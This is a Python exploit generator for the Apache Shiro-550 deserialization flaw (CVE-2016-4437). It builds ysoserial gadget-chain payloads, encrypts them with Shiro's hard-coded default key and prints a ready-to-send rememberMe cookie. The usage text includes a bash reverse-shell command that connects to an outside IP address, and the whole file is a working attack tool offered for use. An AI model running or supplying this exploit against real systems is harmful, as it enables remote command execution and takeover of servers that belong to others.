#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Shiro-550 (CVE-2016-4437) Payload 一键生成器
支持 CommonsCollections1/3/5/6/CC/CB/CB1 等链

用法:
    python gen_payload.py                          # 默认 CC6 + calc.exe
    python gen_payload.py whoami                   # CC6 + whoami
    python gen_payload.py CC6 calc                 # 指定链和命令
    python gen_payload.py CommonsBeanutils1 "bash -c '...'"  # 反弹 shell

依赖:
    pip install pycryptodome
    java -jar ysoserial-all.jar (需下载)
"""

import base64
import os
import subprocess
import sys
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

# Shiro 1.2.4 默认硬编码密钥
DEFAULT_KEY = "kPH+bIxk5D2deZiIxcaaaA=="
YSOSERIAL_JAR = "ysoserial-all.jar"

def check_env():
    """检查环境"""
    import os.path
    if not os.path.exists(YSOSERIAL_JAR):
        print(f"[-] 错误: 找不到 {YSOSERIAL_JAR}")
        print("[*] 下载地址:")
        print("    https://github.com/frohoff/ysoserial/releases/download/v0.0.6/ysoserial-all.jar")
        sys.exit(1)
    return True

def generate_payload(chain, command):
    """
    生成 Shiro-550 Payload
    
    Args:
        chain: Gadget 链 (CommonsCollections6, CommonsCollections1 等)
        command: 要执行的命令
    
    Returns:
        rememberMe Cookie 值
    """
    print(f"[*] 生成 {chain} payload: {command}")
    
    # 调用 YSOSerial 生成序列化数据
    cmd = ['java', '-jar', YSOSERIAL_JAR, chain, command]
    result = subprocess.run(cmd, capture_output=True)
    
    if result.returncode != 0:
        print(f"[-] YSOSerial 错误: {result.stderr.decode('utf-8', errors='ignore')}")
        return None
    
    payload = result.stdout
    print(f"[+] Payload 大小: {len(payload)} 字节")
    
    # 解密密钥
    key = base64.b64decode(DEFAULT_KEY)
    
    # 生成随机 IV
    iv = os.urandom(16)
    
    # PKCS7 填充
    padded = pad(payload, AES.block_size)
    
    # AES-128-CBC 加密
    cipher = AES.new(key, AES.MODE_CBC, iv)
    encrypted = cipher.encrypt(padded)
    
    # Base64(IV + Ciphertext)
    cookie = base64.b64encode(iv + encrypted).decode()
    
    print(f"[+] Cookie 长度: {len(cookie)} 字符")
    return cookie

def show_usage():
    """显示用法"""
    print("=" * 70)
    print("Shiro-550 (CVE-2016-4437) Payload 生成器")
    print("=" * 70)
    print()
    print("用法:")
    print("  python gen_payload.py [链] [命令]")
    print()
    print("参数:")
    print("  链                    Gadget 链 (默认: CommonsCollections6)")
    print("  命令                  要执行的命令 (默认: calc.exe)")
    print()
    print("支持的链:")
    print("  CommonsCollections1  (CC1)  - 经典链，JDK 7u21 前")
    print("  CommonsCollections3  (CC3)  - JDK 8u71 前")
    print("  CommonsCollections5  (CC5)  - JDK 8u76 前")
    print("  CommonsCollections6  (CC6)  - 最稳定，推荐★")
    print("  CommonsBeanutils1    (CB1)  - 备选方案")
    print()
    print("示例:")
    print("  # 生成 CC6 payload (calc.exe)")
    print("  python gen_payload.py")
    print("  python gen_payload.py whoami")
    print("  python gen_payload.py CC6 calc")
    print()
    print("  # Linux 反弹 shell")
    print('  python gen_payload.py CC6 "bash -c \\\'')
    print("    exec bash -i &>/dev/tcp/10.10.10.10/4444 <&1\\\"")
    print()
    print("=" * 70)

def main():
    # 检查环境
    check_env()
    
    # 解析参数
    if len(sys.argv) == 1:
        # 无参数: 默认 CC6 + calc.exe
        chain = "CommonsCollections6"
        command = "calc.exe"
    elif len(sys.argv) == 2:
        # 1个参数: 默认 CC6 + 命令
        chain = "CommonsCollections6"
        command = sys.argv[1]
    else:
        # 2个参数: 链 + 命令
        chain = sys.argv[1]
        command = sys.argv[2]
    
    # 简写支持
    chain_map = {
        'CC1': 'CommonsCollections1',
        'CC3': 'CommonsCollections3',
        'CC5': 'CommonsCollections5',
        'CC6': 'CommonsCollections6',
        'CB': 'CommonsBeanutils1',
        'CB1': 'CommonsBeanutils1',
    }
    chain = chain_map.get(chain, chain)
    
    # 生成 payload
    cookie = generate_payload(chain, command)
    if not cookie:
        return
    
    # 输出结果
    print("\n" + "=" * 70)
    print("[+] 生成的 Cookie (复制到 Burp):")
    print("=" * 70)
    print(f"rememberMe={cookie}")
    print("=" * 70)
    
    # 保存到文件
    filename = f"payload_{chain}_{command.replace(' ', '_').replace('/', '_')[:20]}.txt"
    with open(filename, 'w') as f:
        f.write(f"rememberMe={cookie}\n")
    print(f"\n[+] 已保存到: {filename}")
    
    # 提供测试命令
    print(f"\n[*] curl 测试命令:")
    print(f"curl http://localhost:8080/ -H \"Cookie: rememberMe={cookie[:60]}...\"")

if __name__ == '__main__':
    if len(sys.argv) > 1 and sys.argv[1] in ('-h', '--help', 'help'):
        show_usage()
        sys.exit(0)
    
    # Banner
    print("=" * 70)
    print("     CVE-2016-4437 (Shiro-550) Payload 生成器")
    print("=" * 70)
    
    main()
